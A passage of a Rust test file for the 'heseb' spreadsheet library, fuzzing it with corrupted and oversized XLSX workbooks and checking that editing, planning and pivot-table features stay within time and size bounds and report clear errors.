        &with_sheet(&wide.replacen("A1:XFD1048576", "D6:XFD1048576", 1)),
        r#"{ "heseb": 1, "cells": { "Invoice": { "B3": 20 } } }"#,
        &limits,
    )
    .expect("a change outside the array formula");
    assert!(ok.left_to_excel >= 1);
    // A formula that many cells share, pointing far away.
    let far = SHEET1.replacen("ref=\"D3:D5\"", "ref=\"D3:XFD1048576\"", 1);
    edit(&with_sheet(&far), CHANGES, &limits).expect("a shared formula with a large range");
    // Formulas that need each other are the file's own trouble: they are
    // left to Excel, and the change goes through.
    let circle = SHEET1.replacen("<f>D6+D7</f>", "<f>D8+D13</f>", 1);
    let done = edit(&with_sheet(&circle), CHANGES, &limits).expect("a file with a circle");
    assert!(done.left_to_excel >= 1);
    // A shared text that does not exist.
    let lost = SHEET1.replacen(
        "<v>6</v></c><c r=\"B3\">",
        "<v>4000000000</v></c><c r=\"B3\">",
        1,
    );
    edit(&with_sheet(&lost), CHANGES, &limits).expect("a text that is missing");
    // Many merged cells and many changes: the work is bounded.
    let mut merges = String::from("<mergeCells count=\"20000\">");
    for i in 0..20_000 {
        merges.push_str(&format!("<mergeCell ref=\"A{0}:B{0}\"/>", 100 + i));
    }
    merges.push_str("</mergeCells>");
    let many = SHEET1.replacen(
        "<mergeCells count=\"1\"><mergeCell ref=\"A12:B13\"/></mergeCells>",
        &merges,
        1,
    );
    let mut cells = String::new();
    for i in 0..200 {
        cells.push_str(&format!("\"AA{}:DZ1000\": 1,", i + 1));
    }
    let json = format!(r#"{{ "heseb": 1, "cells": {{ "Invoice": {{ {cells} "A1": 1 }} }} }}"#);
    match edit(&with_sheet(&many), &json, &limits) {
        Err(heseb::Error::Invalid(p)) => assert!(p[0].message.contains("too many cells"), "{p:?}"),
        other => panic!("{:?}", other.map(|d| d.changed)),
    }
    // Bounds of the reader hold for the editor.
    let small = Limits {
        cells: 10,
        ..Limits::default()
    };
    assert!(matches!(
        edit(&with_sheet(SHEET1), CHANGES, &small),
        Err(heseb::Error::Input(_))
    ));
    assert!(start.elapsed() < std::time::Duration::from_secs(60));
}

/// A small generator of numbers that gives the same numbers every time.
struct Dice(u64);

impl Dice {
    fn roll(&mut self, n: usize) -> usize {
        self.0 ^= self.0 << 13;
        self.0 ^= self.0 >> 7;
        self.0 ^= self.0 << 17;
        (self.0 % n.max(1) as u64) as usize
    }
}

#[test]
fn damaged_workbooks_never_crash() {
    const SNIPPETS: &[&str] = &[
        "<",
        ">",
        "\"",
        "/",
        "&",
        "&amp;",
        "=",
        " ",
        "0",
        "9",
        "-1",
        "1048577",
        "XFD1048576",
        "A1:XFD1048576",
        "t=\"s\"",
        "t=\"e\"",
        "t=\"inlineStr\"",
        "t=\"shared\"",
        "t=\"array\"",
        "ref=\"A1:ZZ99\"",
        "si=\"0\"",
        "<f>",
        "</f>",
        "<v>",
        "</v>",
        "<c r=\"A1\">",
        "</c>",
        "<row r=\"1\">",
        "</row>",
        "{{",
        "}}",
        "<c>",
        "t=\"dataTable\"",
        "hidden=\"1\"",
        "<is><t>",
        "#REF!",
        "1e308",
        "<mergeCell ref=\"A1:C3\"/>",
        "\u{0}",
        "é",
        "<!--",
        "]]>",
        "<![CDATA[",
        "<?x ?>",
    ];
    let limits = Limits {
        calc_steps: 2_000_000,
        ..Limits::default()
    };
    let mut dice = Dice(0x9e37_79b9_7f4a_7c15);
    let (mut opened, mut changed) = (0, 0);
    // First cells that change, then a table that grows.
    let plain = excel_parts(CT_BOOK, SHEET1);
    let grown = fixture::table_parts(
        fixture::ORDERS,
        fixture::ORDERS_TABLE,
        fixture::ORDERS_RULES,
        &[],
    );
    const ROWS: &str = r#"{ "heseb": 1, "tables": { "Orders": { "add": [["a", 1], ["b", { "formula": "=B3*2" }]] } } }"#;
    for round in 0..3000 {
        let table = round % 2 == 1;
        let (base, changes) = if table {
            (&grown, ROWS)
        } else {
            (&plain, CHANGES)
        };
        let mut parts = base.clone();
        // One to three wounds, mostly in the parts with the most structure.
        for _ in 0..=dice.roll(3) {
            let which = match dice.roll(10) {
                0..=3 if table => 6,
                4 if table => parts.len() - 1,
                0..=4 => 4,
                5 => 2,
                6 => 8,
                7 => 7,
                _ => dice.roll(parts.len()),
            };
            let data = &mut parts[which].1;
            if data.is_empty() {
                continue;
            }
            let at = dice.roll(data.len());
            match dice.roll(5) {
                0 => {
                    let end = (at + dice.roll(40)).min(data.len());
                    data.drain(at..end);
                }
                1 => {
                    let end = (at + dice.roll(80)).min(data.len());
                    let piece = data[at..end].to_vec();
                    let to = dice.roll(data.len());
                    data.splice(to..to, piece);
                }
                2 => data[at] = (dice.roll(256)) as u8,
                _ => {
                    let piece = SNIPPETS[dice.roll(SNIPPETS.len())].as_bytes().to_vec();
                    let end = if dice.roll(2) == 0 {
                        at
                    } else {
                        (at + dice.roll(12)).min(data.len())
                    };
                    data.splice(at..end, piece);
                }
            }
        }
        let file = zip_of(&parts);
        if inspect(&file, &limits).is_ok() {
            opened += 1;
        }
        if let Ok(done) = edit(&file, changes, &limits) {
            changed += 1;
            // What was written reads as a workbook, sheet by sheet.
            let mut book = Book::open(&done.xlsx, &ReadLimits::default())
                .unwrap_or_else(|e| panic!("round {round}: {e}"));
            for i in 0..book.sheets.len() {
                if book.sheets[i].cells {
                    let sheet = book
                        .sheet(i)
                        .unwrap_or_else(|e| panic!("round {round}: {e}"));
                    assert!(sheet.ordered, "round {round}");
                }
            }
            assert!(unzip(&done.xlsx).contains_key("[Content_Types].xml"));
        }
    }
    // The test is worth something only if both ways are taken.
    assert!(
        opened > 100 && changed > 50,
        "{opened} opened, {changed} changed"
    );
    assert!(opened < 3000, "every damaged file opened");
}

/// The workbook with the second sheet, or another part, replaced.
fn with_part(name: &str, content: &str) -> Vec<u8> {
    let mut parts = excel_parts(CT_BOOK, SHEET1);
    let part = parts.iter_mut().find(|p| p.0 == name).expect("a part");
    part.1 = content.as_bytes().to_vec();
    zip_of(&parts)
}

fn data_sheet(rows: &str) -> Vec<u8> {
    with_part(
        "xl/worksheets/sheet2.xml",
        &format!(
            "<worksheet xmlns=\"{}\"><sheetData>{rows}</sheetData></worksheet>",
            fixture::MAIN
        ),
    )
}

#[test]
fn existing_workbooks_with_traps_found_in_review() {
    let limits = Limits::default();
    let start = std::time::Instant::now();
    // A text that is cut in the middle of a character.
    let long = format!("<sst><si><t>{}é</t></si></sst>", "a".repeat((1 << 20) - 1));
    inspect(&with_part("xl/sharedStrings.xml", &long), &limits).expect("a long text");
    // Two formulas that claim the same group, one of them unreadable.
    let rows = "<row r=\"1\"><c r=\"A1\"><f t=\"shared\" si=\"0\" ref=\"A1:A2\">B1+1</f></c></row>\
        <row r=\"2\"><c r=\"A2\"><f t=\"shared\" si=\"0\" ref=\"A2:A3\">((</f></c></row>\
        <row r=\"3\"><c r=\"A3\"><f t=\"shared\" si=\"0\"/></c></row>";
    match edit(
        &data_sheet(rows),
        r#"{ "heseb": 1, "cells": { "Data": { "A1": 1 } } }"#,
        &limits,
    ) {
        Err(heseb::Error::Invalid(p)) => assert!(p[0].message.contains("share"), "{p:?}"),
        other => panic!("{:?}", other.map(|d| d.changed)),
    }
    // One part that is two things.
    let mut parts = excel_parts(CT_BOOK, SHEET1);
    for p in &mut parts {
        if p.0 == "xl/_rels/workbook.xml.rels" {
            let t = String::from_utf8_lossy(&p.1).into_owned();
            p.1 = t
                .replace("worksheets/sheet2.xml", "worksheets/sheet1.xml")
                .into_bytes();
        }
    }
    refused(&zip_of(&parts), "for two things");
    // Array formulas that all fill the same cells.
    let mut rows = String::new();
    for r in 1..=2000 {
        rows.push_str(&format!(
            "<row r=\"{r}\"><c r=\"A{r}\"><f t=\"array\" ref=\"A1:Z9000\">1</f></c></row>"
        ));
    }
    refused(&data_sheet(&rows), "fill the same cell");
    // Names that unfold without end, asked for by the order of calculation
    // and by the search for what a formula reads.
    let mut names =
        String::from("<definedNames><definedName name=\"TaxRate\">Data!$B$1</definedName>");
    for i in 1..12 {
        let body = vec![format!("N_{}", i + 1); 900].join("+");
        names.push_str(&format!("<definedName name=\"N_{i}\">{body}</definedName>"));
    }
    names.push_str("<definedName name=\"N_12\">Data!$B$2</definedName></definedNames>");
    let mut parts = excel_parts(
        CT_BOOK,
        &SHEET1.replacen("<f>B3+1</f>", "<f>CUBEVALUE(\"a\",N_1)</f>", 1),
    );
    for p in &mut parts {
        if p.0 == "xl/workbook.xml" {
            let t = String::from_utf8_lossy(&p.1).into_owned();
            let (a, b) = (
                t.find("<definedNames>").expect("names"),
                t.find("</definedNames>").expect("names") + 15,
            );
            p.1 = format!("{}{names}{}", &t[..a], &t[b..]).into_bytes();
        }
    }
    edit(&zip_of(&parts), CHANGES, &limits).expect("names of names");
    let few = Limits {
        calc_steps: 3_000_000,
        ..Limits::default()
    };
    for p in &mut parts {
        if p.0 == "xl/worksheets/sheet1.xml" {
            p.1 = SHEET1.replacen("<f>B3+1</f>", "<f>N_1</f>", 1).into_bytes();
        }
    }
    edit(&zip_of(&parts), CHANGES, &few).expect("names of names that are calculated");
    // A long formula that very many cells share.
    let long = vec!["B1"; 2700].join("+");
    let mut rows = format!(
        "<row r=\"1\"><c r=\"A1\"><f t=\"shared\" si=\"0\" ref=\"A1:A60000\">{long}</f><v>0</v></c></row>"
    );
    for r in 2..=60_000 {
        rows.push_str(&format!(
            "<row r=\"{r}\"><c r=\"A{r}\"><f t=\"shared\" si=\"0\"/><v>0</v></c></row>"
        ));
    }
    edit(&data_sheet(&rows), CHANGES, &few).expect("a shared formula");
    // One long text for very many cells.
    let json = serde_json::json!({ "heseb": 1, "cells": { "Data": { "D1:D100000": "x".repeat(32_767) } } });
    match edit(&with_sheet(SHEET1), &json.to_string(), &limits) {
        Err(heseb::Error::Invalid(p)) => assert!(p[0].message.contains("bytes"), "{p:?}"),
        other => panic!("{:?}", other.map(|d| d.changed)),
    }
    assert!(
        start.elapsed() < std::time::Duration::from_secs(90),
        "{:?}",
        start.elapsed()
    );
}

#[test]
fn long_chains_do_not_exhaust_the_stack() {
    let run = || {
        let chains = [
            vec!["B1"; 2700].join("+"),
            format!("1{}", "%".repeat(8000)),
            format!("{}1", "-".repeat(60)),
            vec!["\"a\""; 2000].join("&"),
        ];
        for chain in &chains {
            let e = heseb::formula::parse(chain).expect("a formula");
            let moved = heseb::build::shift(&e, 1, 0).expect("a moved formula");
            assert_eq!(moved, moved.clone());
            let text = heseb::formula::ast::display(&moved);
            assert!(text.len() >= chain.len());
            let json = serde_json::json!({ "heseb": 1, "sheets": [{ "name": "S",
                "cells": { "A1": { "formula": format!("={chain}") }, "B1": 1 },
                "tables": [{ "at": "D1", "columns": ["a", { "name": "b", "formula": format!("={chain}") }], "rows": [[1, null]] }]
            }] });
            heseb::render(&json.to_string(), &Limits::default()).expect("a workbook");
        }
    };
    std::thread::Builder::new()
        .stack_size(1 << 20)
        .spawn(run)
        .expect("a thread")
        .join()
        .expect("no overflow");
}

#[test]
fn traps_found_in_the_second_review() {
    let limits = Limits::default();
    // A mark repeated without end, and a text too long for a formula.
    let hashes = "#".repeat(8000);
    let got = problems(
        &sheet(&format!(r#""rows": [[{{ "formula": "=A1{hashes}" }}]]"#)),
        &limits,
    );
    assert!(got.contains("one # at most"), "{got}");
    let long = "x".repeat(256);
    let got = problems(
        &sheet(&format!(r#""rows": [[{{ "formula": "=\"{long}\"&1" }}]]"#)),
        &limits,
    );
    assert!(got.contains("255 characters"), "{got}");
    // The budget ends after the subtotal was counted: no wrong number stays.
    let json = sheet(
        r#""rows": [["n"], [1], [2], [4]], "cells": {
            "C1": { "formula": "=SUBTOTAL(9,A2:A4)" },
            "D1:D3000": { "formula": "=SUM($A$1:A1)+ROW()" } },
            "filter": { "range": "A1:A4", "columns": { "n": { "when": ">", "value": 1 } } }"#,
    );
    let tight = Limits {
        calc_steps: 10_000,
        ..Limits::default()
    };
    let r = heseb::render(&json, &tight).unwrap_or_else(|e| panic!("{e}"));
    assert!(!r.calculated);
    let s = fixture::text(&unzip(&r.xlsx), "xl/worksheets/sheet1.xml");
    let c = fixture::cell(&s, "C1");
    assert!(!c.contains("<v>7</v>"), "{c}");
}

#[test]
fn growing_tables_is_bounded() {
    let limits = Limits::default();
    let start = std::time::Instant::now();
    let (rows, table) = (fixture::ORDERS, fixture::ORDERS_TABLE);
    let add = r#"{ "heseb": 1, "tables": { "Orders": { "add": [["a", 1]] } } }"#;
    // Very many cells that share a formula each of them has to get anew.
    let mut many = String::new();
    for r in 10..60_000 {
        let f = if r == 10 {
            "<f t=\"shared\" ref=\"H10:H59999\" si=\"7\">SUM($B$3:$B$4)+H9</f>"
        } else {
            "<f t=\"shared\" si=\"7\"/>"
        };
        many.push_str(&format!("<row r=\"{r}\"><c r=\"H{r}\">{f}</c></row>"));
    }
    let file = fixture::with_table(&format!("{rows}{many}"), table, "");
    let done = edit(&file, add, &limits).unwrap_or_else(|e| panic!("{e}"));
    let s = fixture::text(&unzip(&done.xlsx), "xl/worksheets/sheet2.xml");
    let last = fixture::cell(&s, "H59999");
    assert!(last.contains("<f>SUM($B$3:$B$5)+H59998</f>"), "{last}");
    // A rule for a hundred thousand places.
    let places: Vec<String> = (0..100_000).map(|i| format!("B{}:B4", 3 + i % 2)).collect();
    let rule = format!(
        "<conditionalFormatting sqref=\"{}\"><cfRule type=\"expression\" priority=\"1\"><formula>1</formula></cfRule></conditionalFormatting>",
        places.join(" ")
    );
    let file = fixture::with_table(rows, table, &rule);
    edit(&file, add, &limits).unwrap_or_else(|e| panic!("{e}"));
    // A table that says it ends at the last row, or before it starts.
    let low = table.replace("A2:D5", "A1048573:D1048576");
    let file = fixture::with_table("", &low, "");
    let four = add.replace(r#"["a", 1]"#, r#"["a"], ["a"], ["a"], ["a"], ["a"], ["a"]"#);
    let got = edit(&file, &four, &limits)
        .expect_err("no room")
        .to_string();
    assert!(got.contains("the last row of a sheet"), "{got}");
    let none = table.replace("A2:D5", "A2:D3");
    let got = edit(&fixture::with_table(rows, &none, ""), add, &limits);
    let got = got.expect_err("no data").to_string();
    assert!(got.contains("no row of data"), "{got}");
    let wide = table.replace("A2:D5", "A2:XFD5");
    let got = edit(&fixture::with_table(rows, &wide, ""), add, &limits);
    let got = got.expect_err("names missing").to_string();
    assert!(got.contains("does not name all its columns"), "{got}");
    assert!(start.elapsed().as_secs() < 60, "{:?}", start.elapsed());
}

#[test]
fn many_formulas_that_wait_for_each_other() {
    // Very many cells read before a formula that may fill them, and very
    // many formulas that fill cells.
    let mut rows = String::from(
        "<row r=\"1\"><c r=\"A1\" cm=\"1\"><f t=\"array\" ref=\"A1:A2\">SEQUENCE(2)*SUM(C1:C50000)</f></c><c r=\"C1\"><f>D1+1</f></c></row>",
    );
    for r in 2..50_000 {
        rows.push_str(&format!(
            "<row r=\"{r}\"><c r=\"C{r}\"><f>D{r}+1</f></c><c r=\"F{r}\" cm=\"1\"><f t=\"array\" ref=\"F{r}:G{r}\">{{1,2}}</f></c></row>"
        ));
    }
    let start = std::time::Instant::now();
    let json = r#"{ "heseb": 1, "cells": { "Data": { "J1": 1 } } }"#;
    edit(&data_sheet(&rows), json, &Limits::default()).unwrap_or_else(|e| panic!("{e}"));
    assert!(start.elapsed().as_secs() < 60, "{:?}", start.elapsed());
}

#[test]
fn comments_are_bounded() {
    let start = std::time::Instant::now();
    let many = |cells: &str| {
        sheet(&format!(
            r#""cells": {{ "{cells}": {{ "value": 1, "comment": "x" }} }}"#
        ))
    };
    let p = problems(&many("A1:A20001"), &Limits::default());
    assert!(p.contains("up to 20000 comments"), "{p}");
    heseb::render(&many("A1:B10000"), &Limits::default()).unwrap_or_else(|e| panic!("{e}"));
    // A comment and its answers may be longer together than a note can be.
    let long = "\u{1F600}".repeat(16_000);
    let cell = format!(
        r#"{{ "comment": {{ "comment": "{long}", "replies": [{{ "comment": "{long}" }}] }} }}"#
    );
    heseb::render(
        &sheet(&format!(r#""rows": [[{cell}]]"#)),
        &Limits::default(),
    )
    .unwrap_or_else(|e| panic!("{e}"));
    let note = format!(r#""rows": [[{{ "note": "{}" }}]]"#, "n".repeat(32_750));
    let p = problems(&sheet(&note), &Limits::default());
    assert!(p.contains("it can have 32713"), "{p}");
    assert!(start.elapsed().as_secs() < 30, "{:?}", start.elapsed());
}

#[test]
fn wide_tables_and_waiting_columns_are_bounded() {
    let start = std::time::Instant::now();
    // Thousands of calculated columns, none with a formula in its rows.
    let (mut heads, mut columns, mut data) = (String::new(), String::new(), String::new());
    let name = |c: usize| heseb::addr::col_name(c as u32);
    for c in 0..4000 {
        heads.push_str(&format!(
            "<c r=\"{}1\" t=\"inlineStr\"><is><t>c{c}</t></is></c>",
            name(c)
        ));
        columns.push_str(&format!(
            "<tableColumn id=\"{}\" name=\"c{c}\"><calculatedColumnFormula>1+1</calculatedColumnFormula></tableColumn>",
            c + 1
        ));
    }
    for r in 2..=20_000 {
        data.push_str(&format!("<row r=\"{r}\"><c r=\"A{r}\"><v>1</v></c></row>"));
    }
    let table = format!(
        "<table xmlns=\"{}\" id=\"1\" name=\"T\" displayName=\"T\" ref=\"A1:{}20000\"><tableColumns count=\"4000\">{columns}</tableColumns></table>",
        fixture::MAIN,
        name(3999)
    );
    let file = fixture::with_table(&format!("<row r=\"1\">{heads}</row>{data}"), &table, "");
    let add = r#"{ "heseb": 1, "tables": { "T": { "add": [[]] } } }"#;
    let done = edit(&file, add, &Limits::default()).unwrap_or_else(|e| panic!("{e}"));
    assert_eq!(done.rows_added, 1);
    // Formulas one below the other that fill nobody knows how many cells,
    // each of which needs the next one.
    let cells: Vec<String> = (1..20_000)
        .map(|r| {
            format!(
                "\"A{r}\": \"=SEQUENCE(C{r})\", \"C{r}\": \"=SUM(A{}:B{})\"",
                r + 1,
                r + 1
            )
        })
        .collect();
    let limits = Limits {
        calc_steps: 20_000_000,
        ..Limits::default()
    };
    let _ = heseb::plan(
        &sheet(&format!("\"cells\": {{ {} }}", cells.join(","))),
        &limits,
    );
    assert!(start.elapsed().as_secs() < 60, "{:?}", start.elapsed());
}

#[test]
fn adding_up_pivot_tables_is_bounded() {
    // Many fields on both sides make very many groups of few rows.
    let heads: Vec<String> = (0..24).map(|i| format!("\"f{i}\"")).collect();
    let rows: Vec<String> = (0..60)
        .map(|r| {
            let cells: Vec<String> = (0..24).map(|c| (r * 31 + c).to_string()).collect();
            format!("[{}]", cells.join(","))
        })
        .collect();
    let json = format!(
        r#"{{ "heseb": 1, "sheets": [{{ "name": "D", "rows": [[{}],{}] }},
            {{ "name": "P", "pivots": [{{ "source": "D!A1:X61", "rows": [{}], "columns": [{}], "values": ["f23"] }}] }}] }}"#,
        heads.join(","),
        rows.join(","),
        heads[..11].join(","),
        heads[11..22].join(",")
    );
    let tight = Limits {
        cells: 2000,
        ..Limits::default()
    };
    let p = heseb::plan(&json, &tight).unwrap_or_else(|e| panic!("{e}"));
    assert!(
        p.warnings
            .iter()
            .any(|w| w.message.contains("too much to add up")),
        "{:?}",
        p.warnings
    );
    assert!(p.sheets[1].cells.is_empty());
    let p = heseb::plan(&json, &Limits::default()).unwrap_or_else(|e| panic!("{e}"));
    assert!(p.warnings.is_empty() && p.sheets[1].cells.len() > 1000);
}

#[test]
fn pivot_tables_of_many_fields_and_formulas_around_them() {
    // Every row a group of its own at each of 63 depths.
    let heads: Vec<String> = (0..64).map(|i| format!("\"f{i}\"")).collect();
    let rows: Vec<String> = (0..3000)
        .map(|r| {
            let cells: Vec<String> = (0..64).map(|c| (r * 64 + c).to_string()).collect();
            format!("[{}]", cells.join(","))
        })
        .collect();
    let json = format!(
        r#"{{ "heseb": 1, "sheets": [{{ "name": "D", "rows": [[{}],{}] }},
            {{ "name": "P", "pivots": [{{ "source": "D!A1:BL3001", "rows": [{}], "values": ["f63"] }}] }}] }}"#,
        heads.join(","),
        rows.join(","),
        heads[..63].join(",")
    );
    let start = std::time::Instant::now();
    let p = heseb::plan(&json, &Limits::default()).unwrap_or_else(|e| panic!("{e}"));
    assert_eq!(p.sheets[1].pivots.len(), 1);
    assert!(start.elapsed().as_secs() < 60, "{:?}", start.elapsed());

    // Running totals that all read each other and, at the end, the pivot.
    let rows: Vec<String> = (2..1000)
        .map(|r| format!(r#"[{{ "formula": "=SUM(A$1:A{})" }}]"#, r - 1))
        .collect();
    let json = format!(
        r#"{{ "heseb": 1, "sheets": [{{ "name": "D", "rows": [["k", "v"], ["a", 1]] }},
            {{ "name": "P", "pivots": [{{ "source": "D!A1:B2", "rows": ["k"], "values": ["v"] }}] }},
            {{ "name": "R", "rows": [[{{ "formula": "=P!B2" }}],{}], "cells": {{ "C1": {{ "formula": "=1+1" }} }} }}] }}"#,
        rows.join(",")
    );
    let p = heseb::plan(&json, &Limits::default()).unwrap_or_else(|e| panic!("{e}"));
    assert!(p.warnings.is_empty(), "{:?}", p.warnings);
    let last = &p.sheets[2].cells[&(998, 0)].content;
    let heseb::build::Content::Formula(f) = last else {
        panic!("{last:?}");
    };
    assert_eq!(f.result, Some(heseb::formula::Value::Num(2f64.powi(997))));
}

#[test]
fn parts_named_again_and_again_are_read_once() {
    let notes = format!(
        "<comments xmlns=\"{}\"><authors><author>a</author></authors><commentList>{}</commentList></comments>",
        fixture::MAIN,
        "<comment ref=\"H1\" authorId=\"0\"><text><t>x</t></text></comment>".repeat(20_000)
    );
    let mut parts = fixture::table_parts(
        fixture::ORDERS,
        fixture::ORDERS_TABLE,
        "",
        &[("xl/comments1.xml", &notes)],
    );
    let rels = parts
        .iter_mut()
        .find(|p| p.0 == "xl/worksheets/_rels/sheet2.xml.rels")
        .unwrap();
    let more: String = (0..2000)
        .map(|i| format!("<Relationship Id=\"rId{}\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/comments\" Target=\"../comments1.xml\"/>", i + 100))
        .collect();
    let text = String::from_utf8(rels.1.clone()).unwrap();
    rels.1 = text
        .replace("</Relationships>", &format!("{more}</Relationships>"))
        .into_bytes();
    let file = fixture::zip_of(&parts);
    let start = std::time::Instant::now();
    let add = r#"{ "heseb": 1, "tables": { "Orders": { "add": [["a", 1]] } } }"#;
    edit(&file, add, &Limits::default()).unwrap_or_else(|e| panic!("{e}"));
    assert!(start.elapsed().as_secs() < 10, "{:?}", start.elapsed());
}

#[test]
fn putting_rows_in_is_bounded() {
    let start = std::time::Instant::now();
    let add = r#"{ "heseb": 1, "tables": { "Orders": { "add": [["a", 1], ["b", 2], ["c", 3], ["d", 4], ["e", 5]] } } }"#;
    // Very many cells below that share a formula.
    let mut many = String::new();
    for r in 10..60_000 {
        let f = if r == 10 {
            "<f t=\"shared\" ref=\"H10:H59999\" si=\"7\">SUM($B$3:$B$4)+H9</f>"
        } else {
            "<f t=\"shared\" si=\"7\"/>"
        };
        many.push_str(&format!("<row r=\"{r}\"><c r=\"H{r}\">{f}</c></row>"));
    }
    let file = fixture::with_table(
        &format!("{}{many}", fixture::ORDERS),
        fixture::ORDERS_TABLE,
        "",
    );
    let done = edit(&file, add, &Limits::default()).unwrap_or_else(|e| panic!("{e}"));
    let s = fixture::text(&unzip(&done.xlsx), "xl/worksheets/sheet2.xml");
    // The empty rows 6 to 8 are not used: whole rows go in above row 9.
    let rows: Vec<&str> = s.split("<row ").collect();
    let last = rows.last().unwrap();
    assert!(last.contains("SUM($B$3:$B$9)+H"), "{last}");
    assert!(start.elapsed().as_secs() < 60, "{:?}", start.elapsed());

    // Parts that are broken, or say impossible places.
    let drawing = |row: &str| {
        let xml = format!(
            "<d><twoCellAnchor><from><row>{row}</row></from><to><row>{row}</row><rowOff>0</rowOff></to><sp/></twoCellAnchor></d>"
        );
        let mut parts = fixture::table_parts(
            fixture::ORDERS,
            fixture::ORDERS_TABLE,
            "",
            &[("xl/drawings/drawing9.xml", &xml)],
        );
        for p in &mut parts {
            if p.0 == "xl/worksheets/_rels/sheet2.xml.rels" {
                p.1 = String::from_utf8_lossy(&p.1)
                    .replace("</Relationships>", "<Relationship Id=\"rId9\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/drawing\" Target=\"../drawings/drawing9.xml\"/></Relationships>")
                    .into_bytes();
            }
        }
        fixture::zip_of(&parts)
    };
    for row in [
        "-1",
        "4294967295",
        "99999999999999999999",
        "x",
        "",
        "1048575",
    ] {
        let _ = edit(&drawing(row), add, &Limits::default());
    }
}

#[test]
fn long_texts_over_ranges_are_bounded() {
    let start = std::time::Instant::now();
    let long = "x".repeat(32_000);
    for cell in [
        format!(r#"{{ "comment": "{long}" }}"#),
        format!(r#"{{ "note": "{long}" }}"#),
        format!(r#"{{ "value": "{long}" }}"#),
        format!(r#"{{ "formula": "=LEN(\"{}\")" }}"#, &long[..200]),
    ] {
        let json = format!(
            r#"{{ "heseb": 1, "sheets": [{{ "name": "S", "cells": {{ "A1:Z150000": {cell} }} }}] }}"#
        );
        let limits = Limits {
            text_bytes: 4 << 20,
            ..Limits::default()
        };
        let e = heseb::plan(&json, &limits).map(|_| ());
        let e = e.expect_err("too much").to_string();
        assert!(e.contains("more than 4 MB of texts"), "{e}");
    }
    // One text as the result of many formulas.
    let json = format!(
        r#"{{ "heseb": 1, "sheets": [{{ "name": "S", "rows": [["{long}"]], "cells": {{ "B1:B200": {{ "formula": "=$A$1" }} }} }}] }}"#
    );
    let limits = Limits {
        text_bytes: 1 << 20,
        ..Limits::default()
    };
    let p = heseb::plan(&json, &limits).unwrap_or_else(|e| panic!("{e}"));
    assert!(
        p.warnings
            .iter()
            .any(|w| w.message.contains("are left out")),
        "{:?}",
        p.warnings
    );
    assert!(start.elapsed().as_secs() < 60, "{:?}", start.elapsed());
}

#[test]
fn pivot_tables_over_many_columns() {
    let start = std::time::Instant::now();
    let cells = |f: &dyn Fn(usize) -> String| (0..16_000).map(f).collect::<Vec<_>>().join(",");
    let heads = cells(&|i| format!("\"h{i}\""));
    let pivots = (0..40)
        .map(|i| format!(r#"{{ "source": "S!A1:WQJ2", "at": "A{}", "rows": ["h{i}"], "values": ["h15999"] }}"#, 1 + i * 10))
        .collect::<Vec<_>>()
        .join(",");
    let json = format!(
        r#"{{ "heseb": 1, "sheets": [{{ "name": "S", "rows": [[{heads}], [{}]] }}, {{ "name": "P", "pivots": [{pivots}] }}] }}"#,
        cells(&|i| i.to_string())
    );
    if let Err(e) = heseb::plan(&json, &Limits::default()) {
        panic!("{e}");
    }
    assert!(start.elapsed().as_secs() < 30, "{:?}", start.elapsed());
}

#[test]
fn data_of_odd_shapes_is_bounded() {
    let start = std::time::Instant::now();
    let rows = |n: usize, f: &dyn Fn(usize) -> String| (0..n).map(f).collect::<Vec<_>>().join(",");
    let book = |data: &str| {
        format!(r#"{{ "heseb": 1, "data": {{ "d": [{data}] }}, "sheets": [{{ "name": "S" }}] }}"#)
    };
    // Every row has a key of its own.
    let e = heseb::plan(
        &book(&rows(8000, &|i| format!(r#"{{ "k{i}": 1 }}"#))),
        &Limits::default(),
    );
    let e = e.map(|_| ()).expect_err("too many gaps").to_string();
    assert!(e.contains("leave out too many columns"), "{e}");
    let fine = book(&rows(1000, &|i| format!(r#"{{ "k{i}": 1 }}"#)));
    assert!(heseb::plan(&fine, &Limits::default()).is_ok());

    // One long text for many columns.
    let cols = rows(300, &|i| format!(r#"{{ "name": "c{i}" }}"#));
    let json = format!(
        r#"{{ "heseb": 1, "sheets": [{{ "name": "S", "tables": [{{ "name": "T", "columns": [{cols}], "rows": [[1]] }}] }}] }}"#
    );
    let file = heseb::render(&json, &Limits::default()).unwrap_or_else(|e| panic!("{e}"));
    let fields = rows(300, &|i| format!(r#""c{i}": "x""#));
    let edit = format!(
        r#"{{ "heseb": 1, "data": {{ "d": [{{ "x": "{}" }}] }}, "tables": {{ "T": {{ "from": "d", "fields": {{ {fields} }} }} }} }}"#,
        "x".repeat(2 << 20)
    );
    let e = heseb::edit::edit(&file.xlsx, &edit, &Limits::default()).map(|_| ());
    let e = e.expect_err("too much").to_string();
    assert!(e.contains("more than 512 MB"), "{e}");
    assert!(start.elapsed().as_secs() < 30, "{:?}", start.elapsed());
}

#[test]
fn long_labels_of_pivot_tables_are_bounded() {
    let pivots = |many: u32| {
        (0..many)
            .map(|i| {
                format!(
                    r#"{{ "source": "S!A1:B51", "at": "A{}", "rows": ["k"], "values": ["v"] }}"#,
                    1 + i * 70
                )
            })
            .collect::<Vec<_>>()
            .join(",")
    };
    let book = |many: u32, n: u32| {
        let pivots = pivots(many);
        format!(
            r#"{{ "heseb": 1, "sheets": [{{ "name": "S", "rows": [["k", "v"]], "cells": {{ "A2:A51": {{ "formula": "=REPT(\"x\",{n})&ROW()" }}, "B2:B51": 1 }} }}, {{ "name": "P", "pivots": [{pivots}] }}] }}"#
        )
    };
    let limits = Limits {
        text_bytes: 2 << 20,
        ..Limits::default()
    };
    let p = heseb::plan(&book(8, 4000), &limits).unwrap_or_else(|e| panic!("{e}"));
    let told = p
        .warnings
        .iter()
        .filter(|w| w.message.contains("labels are too long"));
    assert!(told.count() >= 2, "{:?}", p.warnings);
    let p = heseb::plan(&book(20, 40), &limits).unwrap_or_else(|e| panic!("{e}"));
    assert!(p.warnings.is_empty(), "{:?}", p.warnings);
    let e = heseb::plan(&book(20, 4000), &limits).map(|_| ());
    let e = e.expect_err("too much").to_string();
    assert!(e.contains("labels of all pivot tables come to more"), "{e}");
}

#[test]
fn data_is_read_as_it_comes_in() {
    let book = r#"{ "heseb": 1, "data": { "d": [{ "a": "own" }] }, "sheets": [{ "name": "S", "tables": [{ "from": "d", "columns": [{ "name": "a" }, { "name": "b" }] }] }] }"#;
    let read = |data: &str, limits: &Limits| {
        heseb::parse_with_data(book, Some(data), limits).map(|wb| wb.data["d"].clone())
    };
    let all = Limits::default();
    // Keys in any order, missing, and twice.
    let d = read(
